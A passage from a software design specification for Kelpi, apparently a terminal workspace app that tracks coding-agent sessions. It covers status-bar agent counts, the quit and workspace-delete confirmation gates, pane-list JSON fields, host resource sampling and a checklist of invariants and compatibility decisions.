  never turn the tray dot to waiting and never reach the title count (§7.6). The tray
  tooltip names them apart (`Kelpi - 1 running, 5 muted`).
- On app activation (user switches to the app), the badge is cleared immediately
  and indicators refresh (`status.acknowledgeActivation()` on window `focus`,
  `packages/shell/src/main.ts:556-558`; the focused pane's 600 ms acknowledgment timer
  is also scheduled, §5.8).

### 8.5 Focus-navigation ordering invariant

When jumping to a pane from a popover/notification while the main window isn't
key: raise/activate the window FIRST, then set the active workspace, then focus
the target pane *after* the window has restored its old first responder (e.g. next
tick). Otherwise the window restoring its previous focused surface re-emits a
focus event for the OLD pane and reverts the selection (this bug is real; the
ordering is the fix). For same-workspace jumps from the footer popover, the app
instead makes the target surface first responder immediately while the popover
still holds key. In the web client every "jump to pane" affordance guarantees the
final focus state is the target pane, immune to focus-restoration races: workspace
first, pane last (`packages/client/src/state/notifications.ts`).

---

## 9. Footer status bar (bottom chrome)

24 px-high footer, 11 px font, secondary text color. Left = focused-pane context;
right = system stats + global agent counts + clock.

### 9.1 Left section (focused pane of the active workspace)

`cwd` (home-abbreviated to `~`, middle-truncated) · branch (with branch icon) ·
git diff stats (`doc N +A -B`, matching repo association by longest worktree-path
prefix of the pane cwd; hidden when clean/untracked) · **agent section**.

Agent section renders **only when `pane.agentSessionID != null`**:

- `running`: the kind label (`agentKind ?? "claude"`) in the amber `activeAgent`
  color, plus — only when `agentStartedAt` is set — a live elapsed label ticking
  every second.
- `waitingForInput`: `"awaiting input"` in `statusWaiting` blue.
- `idle`: nothing.

### 9.2 Elapsed label format (`chromeElapsedLabel`)

Shared by footer, pane header, and popovers (`packages/client/src/chrome/theme.ts:545`;
both arguments are epoch milliseconds). `total = max(0, floor(now - start))`
seconds:

- hours > 0 → `"<h>h <m>m"`
- else minutes > 0 → `"<m>m <s>s"`
- else → `"<s>s"`

Examples: `9s`, `4m 9s`, `1h 3m`. Ticks on a 1-second UI timer (view-layer only —
never dispatches state actions).

### 9.3 Right section — global agent counts

Three count items, in order, each `dot · count · label` (count is monospaced,
fixed-width so single→double digit doesn't shift layout):

- **running** (`statusRunning` dot): panes with status `running`.
- **waiting** (`statusWaiting` dot): panes with status `waitingForInput` in unmuted
  workspaces.
- **muted** (tertiary dot), only while its count is above 0: panes with status
  `waitingForInput` in muted workspaces (§7.6), so the row reads `2 waiting · 5 muted`
  rather than asking for attention the owner turned off. Its popover is titled
  "Awaiting input, muted".
- **inactive** (`statusInactive` dot): panes with `agentSessionID != null` AND
  status `idle` — an attached-but-idle (resumable) agent.

Counts sum over all workspaces' **visible panes** (not parked). Followed by a live
hour:minute clock in the viewer's locale (12- or 24-hour per OS setting, so `2:52 PM`
on a US machine and `14:52` on a UK one; `clockLabel`,
`packages/client/src/chrome/theme.ts:558`), ticking on the shared 1-second timer.

A count item with value > 0 is clickable → opens a 252 px-wide popover titled
"Running agents" / "Awaiting input" / "Inactive agents", listing each matching
pane as `workspaceColorDot workspaceName · paneTitle` (title = `pane.label ??
pane.title ?? pane.workingDirectory`, `packages/client/src/App.tsx:4971`: the
user's own label wins over the OSC title, and an unlabelled, untitled pane shows
its cwd rather than a generic "Shell", the same precedence the command palette's
pane rows use, shell-ui.md §7), with a live elapsed label on the right **for the
running list only** (when `agentStartedAt` is set). The Swift ordered it
`title ?? label ?? "Shell"`, and the Electron tray rows (§8.3,
`packages/shell/src/agents.ts:97`) still do; the client's label-first order is
deliberate and shared across its surfaces (issue #57 agl-07). Rows are buttons: clicking switches
to the workspace + focuses the pane (see §8.5 focus-ordering) and closes the
popover. A 0-count item is inert (plain, non-interactive). Empty list inside an
open popover shows "None.".

### 9.4 Pane header agent badge

Every pane has a header; on the right side, **for shell panes with
`agentSessionID != null`**, the badge from §5.9 renders:

- Running: `claude · 4m 9s` (or `codex · …`) — kind label; `·` + live elapsed only
  when `agentStartedAt` is set; and when `backgroundTaskCount > 0`, an extra
  `· N running` segment so "running" reads as "working in the background", not a
  stalled clock. 10 px monospaced, amber, on a rounded 14%-amber pill.
- Waiting: `awaiting input`, blue pill.
- The header also has a status dot elsewhere (left of the title): running/waiting
  use the status colors; idle uses tertiary (dimmed when unfocused).
- Header context menu contains the manual "Status" submenu (§5.7): Idle / Running /
  Awaiting Input.

---

## 10. Quit gate

Applies to quitting the Electron shell (⌘Q, the app menu, the tray's Quit Kelpi, a
signal; every path is intercepted via `before-quit`, `packages/shell/src/quit.ts`).
Closing the window is not a termination path: on macOS the app stays alive in the dock.
Quitting the shell **never stops the daemon**: PTYs and agents keep running, and the
next launch (or a browser on the tailnet) re-attaches to exactly the sessions that were
there (`quit.ts:171-177`, "deliberately absent: anything that stops the daemon"). The
gate that survives is the accident guard: ⌘Q is one keystroke from ⌘W. Decision
procedure:

1. Flush any pending debounced markdown/scratchpad autosaves (`flushPendingSaves`),
   bounded by `QUIT_FLUSH_TIMEOUT_MS` = 750 ms so a flush can never hold the app
   hostage (`quit.ts:111, 158-168`). Runs on every path, including the one that shows
   no dialog. Nothing stops graft sessions.
2. If `confirm-quit-when-active` is **false** → quit. This is a daemon general setting
   (default **true**; `packages/protocol/src/ws/settings.ts:41-49`; the Settings ▸
   Workspaces toggle writes the same key), read off the shell's status WS snapshot via
   `confirmWhenActive`. When the daemon has not reported a value (no connection yet, an
   older daemon), the shell's local `settings.json` `confirmQuitWhenActive` is the
   fallback (`quit.ts:139-142`), so a ⌘Q while the daemon is unreachable still honours a
   suppression the user set.
3. Compute the **activity summary** over all workspaces (`activitySummary`,
   `packages/shell/src/agents.ts:471-481`):
   - `agentCount` = Σ per-workspace `activeAgentCount`, where a workspace's count
     is its panes **plus parked panes** with status ≠ `idle` (running or waiting),
     muted workspaces included (§7.6: mute silences signals, not processes).
   - `workspaceCount` = number of workspaces with count > 0 (a workspace whose only
     live agents are parked still counts).
4. If the summary is empty → quit with **no dialog** (`shouldConfirmQuit` = setting AND
   `agents > 0`, `packages/shell/src/settings.ts:103-107`).
5. Otherwise a warning (`quitDialogSpec`, `settings.ts:139-150`):
   - Title: `Quit Kelpi?`
   - Body: `<N> agent(s) across <M> workspace(s) are still active. They keep running in
     the background - quitting only closes this window. Reopen Kelpi to attach again.`
     (singular/plural on both nouns; `quitConfirmDetail`, `agents.ts:483-497`). The
     text says the opposite of a "will terminate all sessions" warning on purpose: a
     user who quits by reflex learns their agents survived.
   - Buttons: **Quit** / **Cancel**, with **Cancel** the default (Return key), since ⌘Q
     is the accidental keystroke being guarded and the safe option wins.
   - Suppression checkbox `Don't ask again`: when ticked, persist the setting false
     **regardless of which button was clicked** (honoured even on Cancel,
     `quit.ts:268-269`), written locally first and then through the daemon when it is
     reachable (`quit.ts:145-156`), so an open Settings window re-syncs its toggle.
   - The dialog is shown inside the live renderer when a visible, loaded window exists,
     with the native `dialog.showMessageBox` as the fallback (app-modal when there is no
     window, so a tray or signal quit with no window still asks; `quit.ts:210-245`). A
     second ⌘Q while the dialog is up does not stack another.
6. Quit only on Quit; Cancel aborts.

## 11. Workspace delete gate

Guards deleting a workspace that still has running, waiting or inactive agent panes. Two independent
enforcement points:

### 11.1 GUI gate

Entry points: the sidebar workspace context-menu **Delete** item (disabled when
only one workspace exists), and the ⌘W close-pane path **when closing the last
pane of a workspace** (which deletes the workspace instead of the pane;
`closeFocused`, `packages/client/src/App.tsx:1365-1384`). The ⌘W path sends
`allowLast: true`, so it is the one gesture that may delete the last workspace and
reach the "No workspace selected" state (§11.2).

Decision. `workspaceAgentSummary` counts visible **and parked** panes whose status
is not idle **or** whose `agentSessionID` is not null. Each pane belongs to exactly
one bucket: **running** (`running`), **waiting for input** (`waitingForInput`), or
**inactive** (idle with a bound resumable session). Plain idle panes do not count.
The delete total is the sum of these three buckets. The quit gate's
`activeAgentCount` remains status-only: quitting leaves the daemon and sessions alive.
The `confirmWorkspaceDeleteWhenActive` setting defaults to true; it is a
daemon general setting, config key `confirm-workspace-delete`
(`packages/protocol/src/ws/settings.ts:29-38`), so dialogs and the Settings ▸
Workspaces toggle (`packages/client/src/settings/WorkspacesTab.tsx`) stay in sync
across clients. The two entry points apply it differently:

- The sidebar **Delete** item **always** opens the `Delete “<workspaceName>”?`
  confirmation (`setConfirm({kind:'workspace', ...})`,
  `packages/client/src/chrome/Sidebar.tsx:3894-3907`). It folds the count in only
  when `delete total > 0` AND the setting is true; otherwise the dialog is the
  plain confirmation with no agent line and no suppression box
  (`Sidebar.tsx:5176-5195`).
- The ⌘W last-pane path: if
  `delete total == 0` OR the setting is false, delete immediately with no dialog
  (`packages/client/src/App.tsx:1371-1384`); otherwise open the warning dialog below.
  This is the one route that deletes without a dialog.
- The warning dialog (the sidebar dialog with agent panes, or the ⌘W gate):
  - Title: `Delete “<workspaceName>”?`
  - Body lists nonzero buckets in running / waiting / inactive order, with singular
    or plural nouns per bucket; for example: `This workspace has 1 running agent,
    2 agents waiting for input and 1 inactive agent. Deleting it will close all 4.`
    A single inactive session reads `This workspace has 1 inactive agent. Deleting
    it will close it.` Both GUI routes use the same formatter as the CLI breakdown.
  - Buttons: **Cancel** default; **Delete** destructive.
  - `Don't ask again` suppression box: persists the setting false regardless of
    button, broadcasts for Settings re-sync.
- Delete proceeds only on Delete.

### 11.2 CLI/server gate (`workspace-delete`)

Server-side, independent of the GUI setting:

- Refuses to delete the **last remaining** workspace
  (`{"ok":false,"error":"refusing to delete the last workspace"}`) unless the request
  carries `allow_last: true` (`packages/daemon/src/handlers/app/workspaces.ts:475-478`,
  read at `:633`). Only the GUI's ⌘W-close-last-pane path sends it (§11.1): the one
  route that may reach zero workspaces and the "No workspace selected" state.
  `kelpi workspace delete` and the sidebar Delete item never do, and
  `packages/protocol/src/wire/decode.ts:325-329` deliberately does not decode
  `allow_last` from the wire, so nothing arriving over the control socket can set it.
- Ambiguous name (matches > 1 workspace, non-UUID):
  `{"ok":false,"error":"workspace name is ambiguous: <name> (use the id)"}`;
  unknown → `workspace not found: <name>`.
- **Agent-panes guard**: if `delete total > 0` and `force` (CLI
  `--force`/`-y`) is not set:
  `{"ok":false,"error":"workspace <name> has 1 running agent, 2 agents waiting for input and 1 inactive agent; pass --force to delete anyway","active_agents":4,"running":1,"waiting":2,"inactive":1}`.
  The existing `active_agents` field now holds the delete total, including inactive
  sessions; the three new fields always include zero counts too. `--force` is
  honoured independently of the GUI "Don't ask again" setting.
- Compatibility delta (#241): the single-running-agent error text is unchanged,
  preserving the existing Swift-CLI compat assertion. Waiting agents are no longer
  described as running, inactive sessions now refuse without force, and the reply
  adds the three breakdown fields. These intentionally differ from the shipped
  Swift server; a differential run must allow these deltas.
- Success reply: `{"ok":true,"workspace_id":...,"workspace_name":...,
  "path": <a shell pane's cwd, preferred over other pane types; omitted when the
  workspace has no panes>}`; with worktree cleanup asked for it also carries `worktrees`
  and is sent after the git work (socket-handlers.md §6.4).

---

## 12. `pane list` exposure of agent state

Each entry in the `pane-list` reply (`packages/daemon/src/handlers/pane/list.ts`)
includes (agent-relevant fields):

```jsonc
{
  "id": "…", "type": "shell", "status": "running",       // always present
  "agent_session_id": "6f9a2c9e-…",   // only when attached (full id in JSON;
                                      // the human table truncates it, "-" when none)
  "agent": "codex",                   // last-known kind — set by lifecycle events,
                                      // never cleared; means "agent last seen
                                      // here", NOT "attached now"
  "background_tasks": 2               // only when > 0
}
```

`workspace list` similarly surfaces `agent_session_id` (the first pane carrying
one) and `last_activity_at` per workspace.

---

## 13. SystemStatsService (footer gauges)

Role: purely view-layer host-resource telemetry in the footer. It never touches
agent state and never dispatches actions — it exists in this spec because it lives
in the same status bar and its display rules are specified here. The sampler runs in
the daemon (`packages/daemon/src/stats/sampler.ts`, probes in
`packages/daemon/src/stats/host.ts`), samples the daemon host, and streams snapshots
to clients as `system-stats` messages.

### 13.1 Snapshot shape

```ts
interface SystemStats {
  cpuPercent: number;        // 0..100 aggregate busy across cores
  memUsedBytes: number; memTotalBytes: number;
  loadAverage1m: number;
  netDownBytesPerSec: number; netUpBytesPerSec: number;
  diskReadBytesPerSec: number; diskWriteBytesPerSec: number;
  diskUsedBytes: number; diskTotalBytes: number;
  // derived: memPercent, diskPercent, netTotal, diskIOTotal
}
```

### 13.2 Sampling rules

- Poll cadence **2 s**, gated by the master "show system stats" setting AND at least
  one attached WS client (`packages/daemon/src/boot/compose.ts:576-580`): no work when
  off or when nobody is watching. Turning the sampler off stops the timer and clears
  the history and every rate baseline; turning it on clears them again, takes one
  immediate sample (so the first gauge appears within a frame rather than after a full
  interval) and then samples every 2 s (`sampler.ts:236-252`). First sample of any rate
  metric reports 0 (no baseline yet).
- CPU: delta of busy (user+system+nice+irq) vs total ticks between samples, clamped
  0–100 (`host.ts:47`).
- Memory used: active + wired + compressed pages × page size (the page size is read
  from `vm_stat`'s header, not assumed; Linux uses `MemTotal - MemAvailable` from
  `/proc/meminfo`); total = physical. Memory is a level, not a rate: when the probe
  fails the last known value is carried forward rather than reporting 0
  (`sampler.ts:120-122, 159`).
- Load: 1-minute load average.
- Network: sum in/out byte counters across non-loopback link-layer interfaces.
  **Counter-reset guard**: if the new summed counter is *lower* than the previous
  sample (32-bit per-interface wrap, or an interface disappearing), report 0 for
  that sample rather than computing a wrapped delta (which would spike to ~1.8e19
  and flatten the auto-scaled sparkline).
- Disk I/O: sum cumulative read/write bytes across block-storage drivers; same
  reset-to-0 guard.
- Disk space: used/total of the home volume.

### 13.3 Display

- Six toggleable metrics in canonical order: `cpu, memory, load, network, diskIO,
  diskSpace` — the footer shows the enabled subset (all gated by the master
  toggle).
- Compact labels: cpu/mem/diskSpace `"<n>%"`; load `"%.2f"`; network/diskIO a
  compact rate.
- **Rate formatting**: units `B K M G T`, dividing by **1000** (not 1024) so values
  stay ≤ 3 digits; decimals drop as magnitude grows (`0B/s`, `1.4M/s`, `47M/s`,
  `999M/s`). **Byte formatting** (memory/disk totals): divide by **1024**, one
  decimal above the B unit (`512B`, `1.5G`).
- Optional per-metric sparkline: rolling history of 60 samples (~2 min), recorded
  for *all* metrics even when hidden (so a newly enabled metric has history).
  Percentage metrics scale to fixed 0–100; others auto-scale to the window max.
  Styles: line (optionally filled) or stacked-dots. Color: user hex override or
  theme secondary.
- Hover popover per gauge: display name, verbose detail (e.g. `↓ 1.2M/s ↑ 340K/s`,
  `12.3G / 32.0G`), a larger filled graph, now/min/max/avg over the window, and
  `last N samples · ~2Ns`.

---

## 14. Invariants and edge cases (checklist)

1. Unknown pane id on any lifecycle message → total no-op (no notification, no
   indicator refresh).
2. Lifecycle routing is by pane id across ALL workspaces (background workspaces
   included) and reaches parked panes too.
3. `status` ≠ idle ⇒ counted as an "active agent" by quit/delete gates (which
   include parked panes); footer counts and menu-bar items use visible panes only.
4. Repeated `start` within a run: the elapsed clock only resets on a non-running →
   running transition — but a `start` arriving while `running` first resets status
   to idle (missed stop), so it does restart the clock. Repeated `stop` with
   background work: idempotent (stays running, count updated).
5. `backgroundTaskCount` reset points: `start`, `error`, `session-start`
   (incl. dual-fires), manual override. `stop`/`notification` set it to the wire
   value; a resume keeps it. Never persisted.
6. Notification suppression matrix:
   - stop-synthetic: suppressed when (focused AND app active) OR background work.
   - agent notification: suppressed when focused AND app active (background work
     does NOT suppress). An `idle_prompt` is a candidate only on a `waitingForInput` pane
     with no banner since it last ran, and changes no status unless the pane is `running`
     (§5.3, §7.2).
   - error: never suppressed.
   - OSC: suppressed when focused AND app active.
   - Dock bounce: only on stop, only when app inactive AND no background work.
   - Muted workspace (§7.6): whatever the rows above allow reaches plugin observers
     only, marked `muted: true`; no `notification` / `attention-request` message reaches a
     window session (plugin views see it as a `plugin-event` and must honour `muted`).
     Errors included.
   - "Focused" is §7.1's attended rule: a visible client whose window has focus (when it
     reports one), showing the pane focused in its active workspace.
7. `sessionEnded` only clears a *matching* id — plus the `agentProfileName`
   recorded beside it (out-of-order `/clear` safety) — and always persists
   immediately.
8. Dual-fire ordering: primary message first, then the synthesized
   `sessionStarted` — both carry the same `agent` tag (and the same `profile`,
   when the line reported one). `session-start`, `session-end` and `resume` never
   dual-fire.
9. Resume commands are typed into PTYs only after passing the session-id allowlist;
   null command = skip silently. 2 s delay after surface creation before typing.
   A tuple's recorded profile env applies only when its command passes that same
   allowlist (§6.1 step 3).
10. On state load: capture resume tuples → clear ids + statuses (keep `agentKind`
    and `agentProfileName`) → spawn surfaces → resume → persist (in that order).
11. `kelpi event` exits 0 silently outside a Kelpi pane; exits 1 loudly on bad event
    type or bad `--agent`; never fails on transport errors (warning only, and
    suppressed by default for hooks; `KELPI_SILENT=1` suppresses everywhere,
    `KELPI_VERBOSE_HOOKS=1` re-enables for events).
12. Sub-agent (`agent_id` present) `start`/`stop` events are dropped CLI-side;
    sub-agent `notification`/`resume`/`session-*`/`error` still send.
13. The wire stays byte-compatible: `agent` omitted for claude, `background_tasks`
    omitted when 0.
14. Manual status override: shell panes only, resets background count, does not
    survive relaunch.
15. Focus acknowledgment: 600 ms, latest-wins timer; clears only `waitingForInput`;
    removes the pane's desktop notification; keeps a resume armed.
16. Dock badge shows the *waiting* count only (unmuted workspaces, §7.6); cleared on app
    activation.
17. Menu-bar dot precedence: waiting > running > none.
18. Suppression checkboxes persist even when the dialog is cancelled.
19. Plugin events (§7.7): exactly one `agent.event` per applied hook line (`start`, `stop`,
    `notification`, `error`, `session-start`, `session-end`, `permission-request`; the
    dual-fire adds none), after
    the state change, notification shown or not; none for a muted-for-restart, unknown or
    unowned pane, and none for `resume`.
20. `resume` (§5.11) applies only when its `prompt_key` names a prompt open in this turn and,
    once that prompt is removed, none is left open, a permission, elicitation or untyped
    notification armed the pane for the same session, the pane is not `running`, and nothing
    since has disarmed it (`start`, `stop`, `error`, `session-end`, another session's
    `session-start`, a manual override, an applied resume). It sets `running` and keeps
    `agentStartedAt` and `backgroundTaskCount`; otherwise it changes no status. A tool result
    that names no open prompt is ignored entirely. The turn memory is never persisted or sent.
21. A client that reports `window-focus-report {windowFocused: false}` attends no pane (§7.1,
    #472); one that reports none, or `null`, keeps the pre-#472 rule. `isAppActive` and the
    dock bounce do not read it, and it never re-asserts the active workspace.
22. A notification type that waits on nobody (§5.3) changes no status; one Kelpi does not know
    keeps the old stop transition.

---

## Compatibility rationale

These items record the quirks Kelpi preserves on purpose, and the places where its
daemon-plus-clients architecture deliberately differs from the single-window app it
replaced, so that the pre-port `kelpi` CLI, existing hook scripts and saved state keep
working:

1. **The module is split across daemon and client.** The state machine (§5), session
   binding/resume (§6), wire parsing (§4), notification *decisions* (§7), and the
   gates' server-side guard (§11.2) live in the daemon and work headless with no
   client attached. Elapsed-time ticking, popovers, the 600 ms focus-acknowledgment
   timer, and dialogs are client-side, but the daemon owns the resulting state changes
   (`clearPaneStatus` is the client→daemon `clear-pane-status` message, so multiple
   attached clients converge).
2. **"App active" and "pane focused" have a multi-client definition.** The legacy app
   had exactly one window; Kelpi has N web clients + an Electron shell. The rule
   (`packages/core/src/agent/notifications.ts`, wired in
   `packages/daemon/src/boot/compose.ts:1779-1780`): `isAppActive` = any connected
   client is visible; `isFocused` = that pane is the focused pane of the active
   workspace in a visible client whose window has focus (§7.1; the focus half since #472). The daemon computes notification suppression from
   client focus/visibility reports, and both default to "not active" when no client is
   attached (so notifications fire for headless operation).
3. **Desktop notifications are per-platform.** Electron native notifications in the
   shell (`packages/shell/src/notify.ts`, `status.ts`) and the Web Notifications API
   (with an in-app toast fallback) in browser clients
   (`packages/client/src/state/notifications.ts`). Preserved: the `kelpi-<paneID>`
   replace-on-repost identity, Open (navigate to pane) / Dismiss actions, removal on
   focus acknowledgment, and the suppression matrix. The daemon decides and broadcasts
   to each client; a client renders everything that arrives, with the browser's
   permission state as its only local gate.
4. **Dock badge / bounce / menu-bar icon** are Electron `app.badgeCount` +
   `dock.bounce`, a tray icon with a status dot, and for pure web clients a favicon
   badge / `document.title` count (`packages/client/src/chrome/favicon.ts`).
   Waiting-wins-over-running precedence and clear-on-activation are preserved.
5. **`agentStartedAt` lives in the daemon** (state is central, so it survives workspace
   switches). It is sent to clients as an epoch timestamp in milliseconds; clients
   render the ticking label locally (1 s timer, format §9.2). It remains transient and
   is never persisted.
6. **Persistence contract**: `status`, `agentSessionID`, `agentKind` and
   `agentProfileName` are stored on the pane record; the load-time sequence of §6.1 is
   kept exactly (capture-then-clear, persist after resume). Column naming is free, but
   `pane list --json` keeps emitting `status` (camelCase enum values!),
   `agent_session_id`, `agent`, `background_tasks`.
7. **Resume typing** writes the command text + CR to the PTY (`TerminalInput.sendText`,
   `packages/daemon/src/boot/resume.ts`). The 2 s post-spawn delay and the
   `isSafeSessionID` allowlist are kept: this is a real injection surface
   (socket → DB → PTY).
8. **Wire compatibility is a hard requirement**: the pre-port CLI works unchanged. That
   fixes the six original command names, `pane_id`/`session_id`/`agent`/
   `background_tasks`/`title`/`body`/`message` field names, absent-field defaults,
   the fire-and-forget (no reply) contract, and the dual-fire synthesis being
   server-side (old CLIs rely on it). The verbs added since, `permission-request` (#388)
   and `resume` (#483), make eight; each is additive: an older daemon drops an unknown
   command silently (wire-protocol.md §3), and the CLI never falls back to an older verb in
   its place. An absent `notification_type` keeps the old `notification` behavior, so an
   older CLI's lines mean what they always did.
9. **The `background_tasks` guard is defensive by design**: it's an observed
   Claude Code field. The terminal-exclusion counting stays in the CLI, with the
   terminal-status set ported verbatim (`packages/cli/src/commands/event.ts`).
10. **Gates**: quitting a *client* does NOT kill agents (the daemon keeps PTYs alive;
    that is the architecture's point), so the shell's quit gate (§10) only warns that
    sessions survive and skips the dialog when nothing is active. "Terminate all
    sessions" only happens when the **daemon** stops, and the daemon's own shutdown
    does the flush (persistence) and the bounded PTY kill. The workspace-delete guard
    stays server-side (`--force`), with the client dialog as a UI convenience over the
    same `workspaceAgentSummary` (§11), including inactive resumable sessions.
11. **System stats** sample the *daemon host's* resources (that's where the agents
    run), via Node in the daemon (`os.cpus` / `os.loadavg`; `vm_stat`, `netstat -ibn`
    and `ioreg` on darwin, `/proc` on Linux) and stream to clients; the 2 s cadence,
    60-sample history, counter-reset-to-0 guard, and the 1000-vs-1024 divisor split
    (rates use 1000, byte sizes use 1024) are kept.
12. **Timers do not thrash state**: elapsed labels and the clock are render-side
    only. The only timer that dispatches is the 600 ms clear-status debounce.
13. **Focus-jump ordering** (§8.5): the web client applies "activate workspace,
    then focus pane last" so focus-restoration races can't revert the selection.
14. **`kelpi install-hooks` / doctor** are client-machine-side tools (hooks run where
    the agent CLI runs). If agents run on remote machines over the tailnet, the hooks
    there need `KELPI_SOCKET=tcp:...` to reach the daemon; the hook config itself is
    unchanged. Hooks installed before the Kelpi rename run a bare `nex event ...`; the
    doctor accepts them as wired and the installer's sweep migrates them to the `kelpi`
    form instead of letting them fire twice (§2.1, §2.3).
15. **Manual status override** has a web UI equivalent of the pane-header context
    menu (Status ▸ Idle/Running/Awaiting Input), shell panes only, and rides the same
    daemon action as everything else (`set-pane-status`,
    `packages/daemon/src/ws/sync.ts:727`) so indicators/persistence follow.
